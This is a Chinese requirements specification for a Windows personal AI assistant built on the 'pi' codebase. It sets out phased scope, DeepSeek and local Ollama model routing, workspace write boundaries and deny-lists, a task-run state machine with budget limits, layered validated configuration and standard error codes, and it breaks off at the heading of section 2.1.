# 个人智能体助理需求规格说明书

本文档基于《AI Agents in Depth》（`AI-Agents-in-Depth-zh-CN.pdf`）第 1 至 10 章的工程原则，结合个人使用场景逐章讨论定稿，作为基于 `pi` 二次开发个人智能体助理的总需求与架构基线。

---

## 0. 全局定位与分期总览

### 0.1 核心定位

- **产品形态**：Windows 本机常驻的个人智能体助理，基于当前仓库 `pi`（TypeScript）做二次开发，交互入口直接复用 `pi` 终端 TUI（不做 Web UI，纯文字输入）。面向个人自用场景，实用、低冗余、轻量化优先，重点保护 DeepSeek Prompt Cache 与 8GB 本地显存预算。
- **核心架构原则**：遵循 `Agent = Model + Harness`（上下文管理 + 工具接口 + 约束 + 验证 + 纠正）与全书五大设计模式（提议者-审核者、渐进式披露、只增不改、边界集+保留集、最小 diff + 可回滚）。
- **模型配置与 8GB 显存拓扑**：
  - **主决策模型**：云端 **DeepSeek API**（默认开启思考模式，支持按需切换常规/非思考模式）。
  - **云端异步与多模态通道**（个人自用移除隐私隔离本地分流与文本层凭证扫描/脱敏，仅严守系统 API Key 的 DPAPI 加密存储与子进程环境变量隔离 `PA-SEC-08`）：所有异步文本任务（M1 核心画像 Extractor/Merger、M2 情景记忆蒸馏、C2 结构化压缩摘要、会话标题等）统一走云端 **DeepSeek 非思考模式**；多模态视觉/OCR 与联网搜索统一走云端 API（按需调用）。
  - **本地辅助模型（Ollama，显存稳控在 4.5GB 以内）**：常驻 **`qwen3-4b`**（关闭思考模式 `think: false`、`num_ctx: 2048`，承担 Sidecar 风控以及 1B 前台意图路由，二期再扩展语义动作配额裁判）+ **`bge-m3`**（本地稠密向量化），依赖 Ollama 双模型驻留前提（**`OLLAMA_MAX_LOADED_MODELS >= 2`**），由 1A 公共层 `src/runtime/ollama-client.ts` 与进程内 4 级优先级调度器统一错峰；采用有限长租期（默认 `keep_alive: "30m"`，活跃调用自动续租）保活、**仅进程正常退出（`session_shutdown` `reason === "quit"` 或退出信号）时**主动发送 `keep_alive: 0` 立即释放显存（切会话 `/new`/`/resume`/`/fork`/`/reload` 绝不卸载显存），启动后台预热，本地 Ollama 强制直连绕过本机代理（代理仅作用于外部云端通道），不再本地部署 Reranker 或本地对话模型。
  - **云端精排（Rerank）**：选用国内第三方云端 Rerank 服务（未配置、离线或超时 3 秒时静默回退纯本地 RRF）。
  - **评估 Judge 模型**：选定 **GLM** 作为非 DeepSeek 的异源云端模型（防范同源偏见）。

### 0.2 分期路线图

原一期（MVP）拆分为 **`1A`（核心可用闭环）**、**`1B`（体验增强）**、**`1C`（加固与进化）** 三个渐进阶段：

| 阶段 | 覆盖范围 |
|---|---|
| **1A（核心可用闭环）** | 场景 A（本地 Markdown/TXT/纯文本 PDF 整理，PDF 显式依赖本机 `python3`+`pymupdf` 并支持无解析器降级与加密/扫描/混合 PDF 识别）与场景 B（本地效率与数据处理，含无 Docker 宿主受控降级及有网告知）核心闭环；双目录工作模型（`assistant-workspace` 与 `cwd` 清晰分界、Deny-list 绝对优先于 `cwd` Allow-list、统一 Windows 路径规范化与 `project_key = null` 规则、平铺会话重定向至 `evidence/sessions/` + `/sessions` 过滤管理）；单 Agent + 首批 Skills（替换 `pi` 默认 `preamble`/剔除默认 `docs`、`activeSkills[]` 按分支持久化、已信任项目 Skill 优先）；精简 `TaskRun` 状态机（`todo` 按 `taskId` 隔离、`parentRunId` 续跑继承未结 `taskId`、`verify_cmd` 同步执行与写后回归复跑、模型 `cancelled` 归 `cancelled_todo`、`request_human_input` 确定性判定提问、`verify: "human"` 仅允许后续新轮次置 `true`、补 `waiting_for_approval → cancelled` 且审批期间暂停 `max_duration` 计时、PID+启动时间孤儿收敛、单次运行预算护栏前移 1A、标准 `endReason`）；TypeBox 强校验分层配置（损坏放行 `/doctor`/`/setup`、工作区禁覆安全根与云端 `baseUrl`、工具停用分层生效）与标准错误码契约（`AssistantErrorCode`）；静态前缀 $\le 6,000$ Tokens 软预算、接管 `loadProjectContextFiles` 并直查 `ProjectTrustStore.get(cwd) === true` 门控 `AGENTS.md`（仅限已信任 `cwd`/仓库根）、`<agent_status>` $\le 500$ Tokens（含 P3→P1 裁剪顺序）首帧冻结+`context` 折叠+跳变尾注、`reasoning_content` 三项协议实测复用、5 级指令冲突优先级、入口 `input` 统一落盘 `event.images` 与 TUI 剪贴板临时图路径 + `tool_result` 纯文本图片守卫 + 超长粘贴两级结构感知落盘保护；1A 写前快照 `state/backups/`（> 20MB 升层 3）+ `/undo-edit`（分离 `undo`/`redo` 防乒乓）+ 持久化 `FileStateTracker` 过期读拦截；C1 写时截断（仅豁免 `read` 其余工具全覆、防 `bash`/`grep` 读 `artifacts/` 套娃、检索按条截断）、`SourceIndex` 采集与 1A 原生 `usage`+overflow 自动 compaction 兜底（CJK 估算器用于前缀/状态栏/画像/TOC/粘贴/切分）；四区目录（`evidence/raw_docs/`、`knowledge/` 单仓含 `.gitignore`/`prompts/`/`skills/`、`state/` WAL 含 `active_sessions`/`runtime_flags`、`index/` 纯派生含 `index_meta`）与工作区最小单写锁（`state/writer.lock` + 被动接管 + ULID + `session_shutdown` 按 `reason` 分流）；M1 核心用户画像（CJK `80 / 30 Tokens`、归一化校验+单轮 `hasExternalSource` 受控跨轮确认、1A 分批抽取、串行队列+写前哈希乐观并发+YAML 损坏降级、`suppressed.yaml` 含 ULID `id`、`/memory undo` 单条 item 版本校验逆向恢复、`profile_revoke` 同步撤回工具、`/memory edit` 提权、`lock\|unlock`、全局持久 `/memory off`、3 会话/30 天候选池与 Top-10 粗筛、会话结束与启动巡检触发 + `/fork`/`/clone` 继承水位线 + 确定性 `untrustedExternalInput` 规则）与 M2 情景记忆（Append-Only 事件流+物化 Reducer 含 `UPDATE` 显式清空/`SUPERSEDE` 单条原子/`DELETE` 根 ID/文件序重放、`raw_pointers` 锚点、双池冻结 `Memory TOC`（项目池 5 席）、三轨退场与理论上限 RRF 归一化、按分支与 `/fork`/`/clone` 水位线、12K 蒸馏分片、`distill_jobs` 重试死信与 429 独立退避、`/memory events\|forget\|retry-failed`）；程序记忆 `experience/` 全阶段整篇入库与强制人审 Diff；单库 `index/knowledge.sqlite`（运行时前置核查含 `sqlite-vec` 预过滤 + `Intl.Segmenter` 预分词去停用词 `OR`+`bm25()` FTS5 + `bge-m3` 4–8 条/批 + 1A 公共 `ollama-client.ts` 与 `OLLAMA_MAX_LOADED_MODELS >= 2` + 4 级调度器与离线 FTS5 降级 + 云端 Rerank 3 秒回退 + `source_doc` 同源席位限流）与 `raw_docs/`/`notes/`/`experience/` 结构感知入库（含 BOM/UTF-8/GB18030 解码、加密/扫描/混合 PDF 检测与 `_index.md` 自动维护）、`file_manifest` 增量同步（含本会话写后单文件 FTS5 同步并同事务清旧向量）与 `/reindex`；笔记单轮新建免审（≤ 3 篇）与已有笔记单文件/批量 `apply_note_changeset`（含 `base_sha256` TOCTOU 复核与失败回滚）Diff 确认；`PA-CTX-05` 路径别名/归一化锚点校验与流式后置警告（仅 TUI+Trace/审计）；`/setup` 分级可跳过初始化（含 `git.exe`/局部身份/`.gitignore`、Ollama 双模型驻留与 `python3+pymupdf` 引导）与 `/doctor` 一键体检（含 Node/Git Bash/`python3+pymupdf`/Ollama 双模型/磁盘/`state.sqlite` 完整性与重建/静态前缀明细）；DPAPI 凭证批量加密存储（`-NoProfile -NonInteractive`、`proper-lockfile`+`mtime` 刷新）与完整 provider 环境变量剥离（`PA-SEC-08`）；基础执行安全与 Windows Docker 沙箱（第 4–5 章详审后细化分期）。 |
| **1B（体验增强）** | `intent-router`（去隐私/黏性状态、收窄 `fast_path` 仅审模板/Skill 用户参数、首尾 500 字截断、客户端 ≤ 1,750 Token 预算、1200ms/1500ms 屏障与降级告警、逻辑 `OR` 合并 `untrustedExternalInput`、按轮 `entry_id` 去重防 M1 复扫）；仿 Claude Code 的 TUI 当前分支纯键盘历史轮次选择列表（解耦式回退完整体验）；C2 任务感知结构化摘要（主模型非思考模式、`turn_end`/`agent_before_settle` 同步触发返回 `CompactionEntryDraft`、比例+60K 绝对值双阈值、两级原子切分、无收益 < 15% 冷却防抖、同步返回免审批检查点、`/pin` 20% 上限、`SourceIndex` 展示上限 ≤ 800 Tokens、熔断重置与硬窗兜底）；扫描件/混合 PDF 缺失页云端 OCR（单次 $> 10$ 页成本闸门 + `evidence/parsed_cache/` 持久缓存）与 `evidence/raw_docs/` 下 DOCX/PPTX/HTML/EPUB/图片多格式入库；工具延迟加载与混合检索（`PA-TLS-03`）；联网搜索与云端视觉分析；宿主外联出口管控（含读超长粘贴落盘件联动 `tainted`）、会话内异步打断/队列补充、`monitor_shell` 与跨进程检查点恢复（第 4–6 章详审后细化）。 |
| **1C（加固与进化）** | 自定义用户钩子（`PA-CTX-06`，区分个人全局钩子与外部仓库 `/trust`+哈希复核）；完整评估体系（RAG 消融评估与初始门槛、E2E/轨迹前缀回归集、GLM 异源 Judge、Trace/长期日/月预算与 `/cost`、`/feedback`、消融开关）；手动 `/evolve` 离线持续进化闭环（`experience/`、Skill 最小补丁、确定性脚本沉淀）；Headless 脚本模式、多实例主从自动接管与 schema 迁移（第 6–11 章详审后细化）。 |
| **二期（扩展演进）** | 场景 C（日常事务协同：邮件/日程/IM 远程渠道）与语义动作配额 `ActionBudget`（`PA-RUN-06`，单向棘轮、`limit: 0` 禁令、`scope: 'run'` 沿追问链继承、工具级计次、手动禁令跨分支保留、自适应状态栏与 `/budget`）；场景 D（外部网页/App 自动化：Playwright DOM/SoM + HITL Auth）；本地轻事件源（目录监听、Cron 定时任务、Windows 桌面通知）；长期修剪体检（Curator）；单用户 `unclassified_facts` 聚类建议自定义槽位；多 Agent 协作（星型管理者只读调研子 Agent、子 Agent 结论冲突升级、HTML 渲染截图 Proposer-Reviewer 审核）；PPT/视频等独立多媒体 Skill。 |
| **明确不做** | 自研 Web UI；语音交互（纯文字输入即可）；本地隐私隔离模型分流与文本层明文凭证扫描/脱敏（仅守 `PA-SEC-08` DPAPI 凭证安全存储与环境变量隔离）；磁盘自动备份同步（交由操作系统层自理）；主模型自训练/Mid-training/RL；跨组织 A2A 协议、去中心化 Swarm、群聊辩论、Agent 社会模拟；机器人具身控制；跨厂商主模型自动故障切换。 |

---

## 1. 总体边界与基础架构（第 1 章）

### 1.1 场景边界
一期聚焦 **A. 信息与知识管理**（个人笔记整理、资料调研、PDF/网页提炼）与 **B. 本地效率与开发自动化**（本地文件处理、数据清洗、分析脚本、代码辅助）。其中 **1A** 优先跑通本地 Markdown/TXT/纯文本 PDF 整理与本地数据处理闭环；**1B** 补齐联网调研、网页提炼、扫描件 OCR 与多格式入库；**1C** 补齐评估与离线进化闭环。

### 1.2 编排模式
一期统一采用 **自主拆解（ReAct 循环）**；不在启动前硬编码固定业务工作流模板，而是在后续使用中通过第 9 章离线复盘从高频成功轨迹中沉淀为 Skills 与确定性脚本。

### 1.3 技术底座与 `packages/*` 修改规范
基于 `pi` 现有核心包二次开发，复用其标准消息循环、会话 JSONL 持久化、结构化分段 System Prompt、Agent Skills 渐进式披露、基础文件/终端工具与 `packages/evals` Docker 评估框架。
- **硬约束（先查后建、`pi` 优先复用）**：本规格说明书中所有功能点在进入设计与编码前，**必须先检索当前 `pi` 仓库（`packages/*` 及内置 `extensions/`）**，核查是否存在对应实现、底层原语或相似扩展接口；严格遵循 **“直接复用 > 基于 `ExtensionAPI`/公开接口薄包装扩展 > 确认无可用实现后新建”** 的优先级，严禁重复造轮子；若确认无法复用，须记录已核查的 `pi` 模块路径及不可复用原因。
- **`packages/*` 修改人工确认红线**：默认保持 `packages/*` 零侵入；若确因底层协议缺陷或扩展点缺失必须修改 `packages/*` 源码，**严禁静默修改**，必须先向用户给出最小改动方案、影响面与替代评估，**经人工显式确认后方可改动**，并独立记录补丁清单以备 `pi` 底座升级回归核对。
- **双目录工作模型（`assistant-workspace` 与 `cwd` 清晰分界）与统一路径规范化**：
  - **全项目统一 Windows 路径规范化函数**：层 1 目录边界、`project_key`、`FileStateTracker`、`file_manifest` 与 `SourceIndex` 共享唯一规范化实现——对已存在路径用 `fs.realpath.native` 解析软链接/junction/8.3 短名（新建文件解析其父目录），剥离 Windows 扩展长度前缀 `\\?\`（`\\?\UNC\` 转为 `//`），统一转正斜杠 `/`、全小写、去尾斜杠（保留盘符根如 `c:/`）；
  - **助理主工作区（`assistant-workspace`）**：路径配置在 `%APPDATA%\pi-assistant\assistant.config.json` 的 `workspacePath`（默认单主工作区，允许 CLI `--workspace <dir>` 临时切换用于测试或隔离），独占四区目录（`evidence/`、`knowledge/`、`state/`、`index/`）与工作区级配置覆写。**无论在哪个目录启动，会话 JSONL 一律平铺重定向统一存放在 `<assistant-workspace>/evidence/sessions/`**（不按 cwd 散落于 `~/.pi/`，保 M2 `raw_pointers` 物理路径稳定），通过 `state.sqlite` 的 `project_key` 区分来源项目；**每次 `session_start`（含 `/resume` 跨项目切回后）均按最新 `ctx.cwd` 动态重算 `project_key`、层 1 写边界、`/trust` 门控与 `Memory TOC` 当前项目池**（不在进程启动时写死 `cwd`）；
  - **当前任务目录（`cwd`，即启动目录）与 `project_key = null` 规则**：用于定位静态前缀候选 `AGENTS.md`（受 §2.2 显式信任门控），并在非高危目录下自动作为本会话的「**外部受控目录**」。计算 `project_key` 时：若 `cwd` 位于 Git 仓库内，取仓库根的规范化路径；若为具体非 Git 业务子目录，取 `cwd` 规范化路径；若位于 **`assistant-workspace`（及其子目录）、盘符根目录（如 `C:\`/`D:\`），或非 Git 的 `%USERPROFILE%`、`Desktop`、`Downloads`、`Documents` 等通用目录**，则置 **`project_key = null`**（日常闲聊不占用 `Memory TOC` 的 5 席项目池）；
  - **写边界与 Deny-list 绝对优先规则**：
    - **硬性 Deny-list（绝对优先于 `cwd` Allow-list）**：模型常规文件工具（`write`/`edit` 等）**永久禁止直接写入** `%APPDATA%\pi-assistant\`、`<assistant-workspace>/assistant.config.json`、`evidence/**`（其中 `evidence/raw_docs/` 与 `artifacts/` 仅可读）、`state/**`、`index/**`、`knowledge/.git/**`、`knowledge/memory/**`（须走受控记忆管道）、`knowledge/skills/**` 与 `knowledge/prompts/**`（须走人工命令或 1C `/evolve`）；
    - **高危启动目录降级**：若在盘符根目录、系统目录（`C:\Windows`、`Program Files`）、`%USERPROFILE%`、`%APPDATA%` 或 `assistant-workspace` 本身及其祖先目录启动，**不自动授予 `cwd` 整子树默认可写权限**（确需写入时一律升级走层 3 人工授权）；
    - **默认合法写边界**：非高危 `cwd`（及其未被 Deny-list 排除的子目录，写/改走 1A `/undo-edit` 写前备份与 `FileStateTracker` 保护）+ `<assistant-workspace>/knowledge/notes/`（单轮新建 ≤ 3 篇免审，已有笔记必经 Diff/Changeset 审批）+ `<assistant-workspace>/knowledge/experience/`（**无论新建还是修改，一律强制人工 Diff 审批**，不走新建笔记免审）；越出合法边界的本机路径一律返回 `PATH_OUT_OF_BOUNDS` 或走层 3 人工授权。

### 1.4 精简任务运行状态机与完成口径（`MOD-007`、`PLN-006`）
每次任务运行均生成唯一 `runId`，记录开始/结束时间、预算消耗与终止原因，由 Harness 运行时统一管理精简状态机。**职责分工**：`todo` 是用户可见的工作计划，其状态回答“每一步做到了哪”；`TaskRun` 是 Harness 内部的执行记录，其状态回答“这一轮执行为什么停了”（含与 `todo` 无关的预算、中止、崩溃、错误等原因），不直接展示给用户，仅在异常收尾时向用户补充一行提示。与 `todo` 无关的运行事件（审批等待、预算触顶、用户中止、进程崩溃、模型/工具错误）**只终止当前运行，不改写 `todo` 状态**；`todo` 状态仅由模型调用 `todo` 工具、Harness 的 `verify_cmd` 失败回退与下文 `superseded` 收口三种途径变更：
- **精简状态流转、预算口径与孤儿态收敛**：取消冗余的 `queued` / `planning` / `waiting_for_input` 态，收敛为：`running ⇄ waiting_for_approval`（审批通过/拒绝本次操作后回到 `running`）；**`waiting_for_approval → cancelled`（用户直接按中止键退出整次任务，区别于拒绝单个动作）**；`running → completed / partially_completed / failed / cancelled / budget_exceeded`。交互 TUI 模式下等待审批**不设自动超时**（用户离开后返回仍可继续；若关闭进程则按崩溃收敛），且**进入 `waiting_for_approval` 期间必须暂停 `max_duration` 计时**（仅累计活跃执行时长）；Headless 无人值守模式不进入 `waiting_for_approval`，直接 fail-closed。单次工具调用失败或安全拦截默认回传结果给模型自纠（维持 `running`）；仅当触发不可恢复的系统故障或连续安全熔断时，才终止运行并落为 `failed`（`tool_error` / `security_blocked`）。**单次运行预算护栏前移至 1A**：1A 在进程内强制校验单次运行的 `max_iterations`（按本 `runId` 内 LLM 推理调用轮数计，不含瞬态重试，默认 **`25`**）、`max_duration`（活跃执行时长，扣除审批等待时间，默认 **`15m`**）与 `cost_or_token_limit`（支持同时配置费用与 token 上限，费用按含 Prompt Cache 折扣的真实计费口径计算，两者同配取**任一触顶 OR**），任一触顶立即收敛为 `budget_exceeded`；运行中用户的 `steer`/`followUp` 补充沿用同一 `runId` 且不重置预算，C2 同步压缩归系统维护**不计入**前台单次运行预算（跨会话的日/月长期累计预算归 1C `PA-EVAL-02`；二期 `ActionBudget` 配额耗尽仅拦截对应工具调用，不终止运行）。每次 `TaskRun` 均持久化 `ownerPid` 与 `ownerStartedAt`（进程创建时间），启动巡检 `state/state.sqlite` 时复用 `state/writer.lock` 的同一进程存活判定函数（同时校验 PID 存在且创建时间匹配，防 Windows PID 复用误判），将已退出进程的 `running` / `waiting_for_approval` 孤儿 `TaskRun` 自动收敛为 `failed`（`endReason: "process_crashed"`），同时保留已有检查点供 §6 恢复入口查看。
- **验收条件合并入 `todo`（替代独立 `task_criteria` 工具）与 `verify_cmd` 执行/安全边界**：不再维护独立的 `task_criteria` 工具与并行清单，直接将关键交付的验收条件与验证状态合并为 `todo` 条目的可选字段（`taskId`、`criteria?`、`verify?: "code" | "human"`、`verify_cmd?`、`verified?`、`verified_by?`、`cancel_reason?`、`cancelled_by?: "model" | "system"`），降低模型工具调用开销与状态同步复杂度。其中 `verify: "code"` 表示需由确定性命令验证（如测试、`npm run check`、脚本断言），模型不可自行置 `true`——**执行时机与回归策略**：每当模型调用 `todo` 将含 `verify: "code"` 的条目置为 `completed` 时，Harness **当场同步执行 `verify_cmd`**（退出码为 0 则置 `verified: true`；非 0 则退回 `in_progress` 并将截断后的退出码与 stderr/stdout 立即回传模型当场自纠）；同一 `taskId` 全部条目完成准备收口前，**仅当此前验证通过后又发生过工作区写操作时**再重跑受影响的 `verify_cmd` 防回归（无新增写操作则直接复用已通过结果）。`verify: "human"` 允许模型在**收到用户后续新消息后的新轮次**通过 `todo` 置为 `verified: true`（同时记录 `verified_by: "model_inferred_from_user"` 留审计，同轮未获用户新回复前禁止自置）。**`verify_cmd` 安全与网络约束**：`verify_cmd` 不是特权通道，统一复用当前任务沙箱隔离与第 4 章安全管线（命令语义检测、Sidecar 审查、单条命令超时默认 60s 与 C1 输出截断）；默认继承沙箱断网策略（绝不为 `verify_cmd` 单独开网，若验证缺依赖包则报错回退，由执行阶段经人工授权受控联网安装后再复验）；无 Docker 沙箱降级落到宿主机执行时，遵循 §3.5 / §4.5 的宿主受控执行策略（Headless 无人值守模式直接 fail-closed 并置 `verified: false`）。
- **严格完成口径、跨轮续跑继承与标准 `endReason` 字典**：禁止通过非预期跳转掩盖错误；`todo` 按会话展示但以 `taskId` 归属隔离，运行结束时 Harness 检查**本 run 创建或修改过的 `todo` 所属任务链**；同时，**若上一个 run 结束时其任务链仍存在未完成（`pending` / `in_progress`）或未通过验证的 `todo` 条目，无论其终态与 `endReason` 为何（含 `partially_completed`、`budget_exceeded`、`cancelled` / `user_aborted`、`failed`），经 `parentRunId` 衔接的新 run 均自动继承绑定该活跃 `taskId` 参与结束核验**（防止模型续跑时未调 `todo` 直接口头完结被误判为 `no_todo`；直到该 `taskId` 闭环或用户显式取消/开启全新 `taskId`）。**旧任务链收口（`superseded`）**：当模型通过 `todo` 创建全新 `taskId`、或用户显式取消旧任务时，若旧 `taskId` 仍有未完成条目，由 Harness 确定性地将其置为 `cancelled`（`cancel_reason: "superseded"`、`cancelled_by: "system"`）并解除继承绑定，防止旧条目长期滞留 `in_progress` 误导展示或拖累新任务核验；该收口与模型自行取消（`cancelled_by: "model"`，归 `cancelled_todo`）区分审计，且不计入新任务的完成检查；用户后续要求回到旧任务时，模型可基于原 `taskId` 重新打开相关条目。用户中止后既未续跑也未开启新任务时，未完成条目保持原状态（如 `in_progress`），结合 `TaskRun` 的 `endReason` 如实呈现；不碰 `todo` 且无继承活跃任务链的纯插话/问答走 `no_todo`。**取消“关键/非关键步骤”区分，任务内所有 `todo` 条目均参与完成检查**。存在以下任一情形时**严禁标记为 `completed`**：① 存在未完成（`pending` / `in_progress`）条目；② 存在模型自行 `cancelled` 的条目（取消须附 `cancel_reason`，收敛为 `partially_completed` / `cancelled_todo`）；③ 存在 `verify: "code"` 或 `verify: "human"` 且 `verified !== true` 的条目；④ 存在未完成 `todo` 时模型通过 **`request_human_input`** 工具向用户提问（收敛为 `partially_completed`，`endReason: "awaiting_user_reply"`）。**提问终态确定性判定**：`asked_user`（无未完成 `todo`）与 `awaiting_user_reply`（有未完成 `todo`）**严格以本轮模型调用 `request_human_input` 工具为确定性触发条件**（未调用该工具但存在未完成 `todo` 就停手，统一归 `incomplete_todo`）；用户回复开启新 `runId` 并通过 `parentRunId` 关联。统一标准 `endReason` 枚举：
  - `completed`：`all_done` | `no_todo` | `asked_user`
  - `partially_completed`：`incomplete_todo` | `cancelled_todo` | `verify_failed` | `awaiting_human_verify` | `awaiting_user_reply` | `headless_approval_denied`
  - `failed`：`model_error` | `tool_error` | `security_blocked` | `process_crashed`
  - `cancelled`：`user_aborted`
  - `budget_exceeded`：`cost_or_token_limit` | `max_iterations` | `max_duration`
- **审计与成本归属**：前台所有模型调用、工具执行、审批决策、中断与恢复事件均按 `runId` 关联持久化，支持按 `runId` 还原完整执行链；后台异步任务与系统维护/独立命令（M1 抽取/合并、M2 蒸馏、C2 摘要压缩、会话标题、1B OCR 等）按 `jobId`（附 `sourceSessionId?` 与通道分类 `category`）记录 Trace，**不计入**前台单次任务预算，统一计入 1C 日/月总预算（1C 日/月触顶时同步暂停新后台云端任务）。

### 1.5 模型参数与辅助模型路由（`PA-RUN-05`）
- **推理参数可配与重试策略（直接复用 `pi` 原生能力）**：直接复用 `pi` 内置 `/thinking`、`/model`、`ModelRegistry`（含上下文窗口、最大输出与单价）与 **`RetrySettings`**，不重复注册 `/thinking`；主模型 DeepSeek 默认开启思考模式，**优先通过同一模型的 `pi` 原生 `/thinking`（`thinkingFormat: "deepseek"`）在思考/非思考间切换**，同时兼容端点拆分为独立模型 ID 时经 `/model` 切换，切至思考模式时自动过滤/忽略不兼容的采样参数（如 `temperature`、`top_p`），费用与窗口按目标模式在 `ModelRegistry` 中的定义计算，切换写入 Trace（不修改静态前缀本身，但中途切模式时在 TUI 提示「可能触发一次 Prompt Cache 重建」，并纳入 §2.1 的 1A 实测验证）。前台主模型遇 429 / 5xx / 网络瞬断按 `RetrySettings` 指数退避重试（默认最多 3 次，可配），耗尽后停止当前运行记 `failed (model_error)` 并按标准错误码输出恢复指引。
- **确定性分工路由与本地/云端调度优先级**：
  - **前台本地同步守卫（Ollama `qwen3-4b`，`think: false`、`num_ctx: 2048`）**：通过 **1A 公共层 `src/runtime/ollama-client.ts`**（不耦合 1B `src/intent/` 目录）统一承担 Sidecar 安全审查（默认硬超时 **3000ms**，客户端同样执行 **≤ 1,750 Token 安全预算与超长参数首尾截断**，绝不依赖 Ollama 静默截断）以及 1B 前置意图路由（二期再扩展 `ActionBudget` 裁判）；进程启动时后台异步预热 `qwen3-4b`；
  - **本地向量化（Ollama `bge-m3`）、双模型并发驻留与 4 级调度器**：承担知识库与 M2 情景记忆稠密向量计算；与 `qwen3-4b` 同时驻留（显存稳控在 **4.5GB 以内**）**明确要求本机 Ollama 配置 `OLLAMA_MAX_LOADED_MODELS >= 2`**（防单模型槽位来回驱逐触发冷重载超时，纳入 `/setup` 引导与 `/doctor` 必检），统一采用**有限长租期（默认 `keep_alive: "30m"`，可配，活跃调用自动续租）**保活；**仅在进程正常退出（`session_shutdown` `reason === "quit"` 或退出信号）时**主动发送 `keep_alive: 0` 立即释放显存（会话内 `/new`/`/resume`/`/fork`/`/reload` 触发的 `session_shutdown` 绝不卸载显存）；**本地 Ollama 公共客户端实现 4 级调度优先级：`Sidecar（最高） > intent-router（1B） > 前台检索单条 bge-m3 > 后台 bge-m3 批量索引/蒸馏微批（最低）`**，后台微批单批大小可配（默认 `4–8` 条/批，落地前按本机 P95 耗时校准，防止在途单批堵死紧随其后的前台请求），只要任意高优前台请求在途（含 `before_agent_start` 与 `tool_call` Sidecar 审查），立即暂停新发出的后台 `bge-m3` 微批；**本地 Ollama（`127.0.0.1` / `localhost` / `::1`）强制直连、始终绕过代理**，本机代理配置仅作用于外部云端/联网通道并支持 `noProxy` 域名列表；
  - **云端非思考模型（DeepSeek 常规模式）与前后台限流让路**：承担所有异步文本与总结任务（M1 核心用户画像 Extractor / Merger / 候选池归并、M2 情景记忆蒸馏、C2 对话压缩摘要、会话标题生成等），既保证中文复杂语义精度，又避免与前台 8GB 显存争抢；**前台主模型处于流式生成期间暂停拉起新的后台 DeepSeek 任务，后台因前台让路或遇 429 限流走独立延迟退避队列（不消耗 `distill_jobs` 业务失败的 `retry_count <= 3` 配额；连续让路/限流超过可配退避窗如 30 分钟时暂停并告警）**；
  - **云端 Rerank 与异源 Judge**：精排走国内第三方云端 Rerank 服务（超时 3 秒或离线自动回退本地 RRF）；离线评估 Judge 固定走 **GLM**；视觉/OCR 与联网搜索按需走云端通道；不做跨厂商主模型自动故障切换。
- **窗口与价格表**：优先复用 `pi` 的 `ModelRegistry` 窗口与价格定义，自定义或补充模型的上下文窗口、最大输出 token 与单价从分层配置读取并注入 `ModelRegistry`，供压缩阈值（§2.4）与费用估算（§7.3）使用。

### 1.6 分层强校验配置与标准错误码契约

- **TypeBox 强校验的分层配置**：
  - **路径、覆盖优先级与工作区不可覆写红线**：全局默认配置存放于 `%APPDATA%\pi-assistant\assistant.config.json`（与 DPAPI 凭证 `credentials.dat` 同目录，存个人默认与主工作区路径 `workspacePath`），可选工作区级覆写存放于 `<assistant-workspace>/assistant.config.json`（位于 `knowledge/` Git 仓库外，不纳入版本控制）；优先级从低到高为 **`内置默认 < 全局配置 < 工作区配置 < CLI 参数 / 会话内运行态覆写`**；**工作区级 `assistant.config.json` 严禁覆写 `workspacePath`（防自指循环）、凭证存储路径、核心安全底线开关与云端模型 `baseUrl`**（这些仅允许在全局配置或 CLI 参数中设置）；
  - 所有配置文件与运行态覆写统一使用 **TypeBox Schema** 在加载与修改时执行强校验，非法字段或越界参数直接报错拒绝生效；**配置损坏故障恢复**：若启动时 `assistant.config.json` 语法或 Schema 校验失败，拒绝进入常规对话并报 `CONFIG_INVALID`（标明文件与出错字段/行号），但**放行 `/doctor` 与 `/setup` 进入安全诊断模式**协助定位修复，不锁死运维入口；
  - **显式区分生效层级以保护 KV Cache**：
    - **即时生效层（Hot-Reload）**：超时、重试、代理、`/credentials` 变更、云端 Rerank 开关、日志级别、单次运行预算（1A）/ 日月长期预算（1C）、**工具停用的执行拦截（`tool_call` 守卫立即拒绝调用）**等不影响静态前缀的配置，修改后当前会话立即生效；
    - **下个会话生效层（Session-Locked）**：System Prompt 风格、画像/TOC 注入开关与预算上限、**工具停用的 Schema 移除**（当前会话保持 Tool Definitions 静态前缀不变以保 Prompt Cache，下个会话启动时复用 `pi` 原生 `setActiveTools()` 停止暴露该工具 schema）等影响静态前缀的配置，在 `session_start` 冻结为只读内存快照供本会话全程使用；运行中修改仅校验落盘并在 TUI 提示“静态前缀变更将在下个会话生效”，严禁在活跃会话中途改写静态前缀击穿 Prompt Cache。
- **标准错误码契约（`AssistantErrorCode`）**：
  - 定义跨模块统一的结构化错误契约 `{ code: AssistantErrorCode, message: string, retryable: boolean, details?: Record<string, unknown> }`，覆盖核心域：`CONFIG_INVALID`、`CREDENTIAL_ERROR`、`MODEL_AUTH_ERROR`、`MODEL_TIMEOUT`、`MODEL_RATE_LIMIT`、`CONTEXT_OVERFLOW`、`OLLAMA_UNAVAILABLE`、`INTENT_DEGRADED`、`BUDGET_EXHAUSTED`、`SECURITY_BLOCKED`、`USER_REJECTED`、`SIDECAR_FAIL_CLOSED`、`SANDBOX_UNAVAILABLE`、`TOOL_DISABLED`、`TOOL_EXECUTION_ERROR`、`FILE_STALE_READ`、`PATH_OUT_OF_BOUNDS`、`ENCODING_ERROR`、`COMPACTION_CIRCUIT_OPEN`、`LOCK_TIMEOUT`、`INDEX_CORRUPTED`、`SCHEMA_VERSION_MISMATCH`、`OCR_PAGE_LIMIT_EXCEEDED`、`GIT_ERROR`、`IO_ERROR`、`NETWORK_PROXY_ERROR`、`SESSION_NOT_FOUND`、`INTERNAL_ERROR`；
  - 所有 `pi` / HTTP / Node 底层异常须在助理适配层边界统一归一映射为 `AssistantErrorCode`（未匹配项落入 `INTERNAL_ERROR` 并保留原始 `cause` 进日志）；所有工具返回、状态机异常分支与 TUI 报错均基于该错误码分流处理并输出明确恢复指引。

---

## 2. 上下文工程与对话压缩保真（第 2 章）

### 2.1 会话粒度、解耦式回退与 KV Cache 前缀稳定

